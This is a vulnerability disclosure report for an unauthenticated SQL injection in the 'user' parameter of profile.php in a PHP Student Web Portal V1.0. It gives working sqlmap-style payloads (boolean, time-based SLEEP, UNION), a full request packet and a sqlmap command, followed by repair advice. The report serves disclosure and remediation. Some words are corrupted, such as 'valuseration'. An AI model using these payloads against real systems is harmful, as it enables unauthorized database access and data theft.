# Code-projects STUDENT WEB PORTAL V1.0 profile.php SQL injection
# NAME OF AFFECTED PRODUCT(S)
+ <font style="color:rgb(51, 65, 85);">STUDENT WEB PORTAL</font>

## Vendor Homepage
+ [https://code-projects.org/student-web-portal-in-php-with-source-code/](https://code-projects.org/student-web-portal-in-php-with-source-code/)

# AFFECTED AND/OR FIXED VERSION(S)
## submitter
+ Choco094late

## Vulnerable File
+ profile.php

## VERSION(S)
+ V1.0

## Software Link
+ [https://download-media.code-projects.org/2019/12/STUDENT_WEB_PORTAL_IN_PHP_WITH_SOURCE_CODE.zip](https://download-media.code-projects.org/2019/12/STUDENT_WEB_PORTAL_IN_PHP_WITH_SOURCE_CODE.zip)

# PROBLEM TYPE
## Vulnerability Type
+ SQL injection

## Root Cause
+ A SQL injection vulnerability was userentified within the "profile.php" file of the "STUDENT WEB PORTAL" project. The root cause lies in the fact that attackers can inject malicious code via the parameter "user". This input is then directly utilized in SQL queries without undergoing proper sanitization or valuseration processes. As a result, attackers are able to fabricate input values, manipulate SQL queries, and execute unauthorized operations.

## Impact
+ Exploiting this SQL injection vulnerability allows attackers to gain unauthorized access to the database, cause sensitive data leakage, tamper with data, gain complete control over the system, and even disrupt services. This poses a severe threat to both the security of the system and the continuity of business operations.

# DESCRIPTION
+ During the security assessment of "STUDENT WEB PORTAL", I detected a critical SQL injection vulnerability in the "profile.php" file. This vulnerability is attributed to the insufficient valuseration of user input for the "user" parameter. This inadequacy enables attackers to inject malicious SQL queries. Consequently, attackers can access the database without proper authorization, modify or delete data, and obtain sensitive information. Immediate corrective actions are essential to safeguard system security and uphold data integrity.

# No login or authorization is required to exploit this vulnerability
# Vulnerability details and POC
## Vulnerability location:
+ "user" parameter

## Payload:
```makefile
Parameter: user (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: user=1 AND 2013=2013

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: user=1 AND (SELECT 3600 FROM (SELECT(SLEEP(5)))Gjkq)

    Type: UNION query
    Title: Generic UNION query (NULL) - 14 columns
    Payload: user=1 UNION ALL SELECT NULL,NULL,NULL,CONCAT(0x71707a6a71,0x697255714f6b76675162544f6a676f444273706478765a79464a55436275714a5552794567427562,0x7178716b71),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -
```

## Vulnerability Request Packet
```makefile
GET /student_portal/profile.php?user=1 HTTP/1.1
Host: 192.168.2.103:8888
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.2.103:8888/student_portal/index.php?error=Username%20or%20Password%20is%20empty
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Cookie: dp_url=https%3A%2F%2F2.bp.blogspot.com%2F-oPwiFzGzO_o%2FV8lWeLItEiI%2FAAAAAAAADb4%2FtFg849jD-T0mCsPYvr8KrEEmTu3YZLMJACLcB%2Fs1600%2Fbest-whatsapp-dp-quotes.jpg; user_name=Asad; PHPSESSID=u3a91imuf1ddimjo8uv16656s0
Connection: keep-alive


```

## The following are screenshots of some specific information obtained from testing and running with the sqlmap tool:
```bash
sqlmap -r vuln.txt --dbs
```

<!-- 这是一张图片，ocr 内容为： -->
![](https://cdn.nlark.com/yuque/0/2026/png/43115229/1770030803932-4fa30775-227f-4935-9cb6-93f8674e8a13.png)

# Suggested repair
1. **Employ prepared statements and parameter binding:**  
Prepared statements serve as an effective safeguard against SQL injection as they segregate SQL code from user input data. When using prepared statements, user - entered values are treated as mere data and will not be misconstrued as SQL code.
2. **Conduct input valuseration and filtering:**  
Rigorously valuserate and filter user input data to guarantee that it conforms to the expected format. This helps in blocking malicious input.
3. **Minimize database user permissions:**  
Ensure that the account used to connect to the database has only the minimum required permissions. Avouser using accounts with elevated privileges (such as 'root' or 'admin') for day - to - day operations.

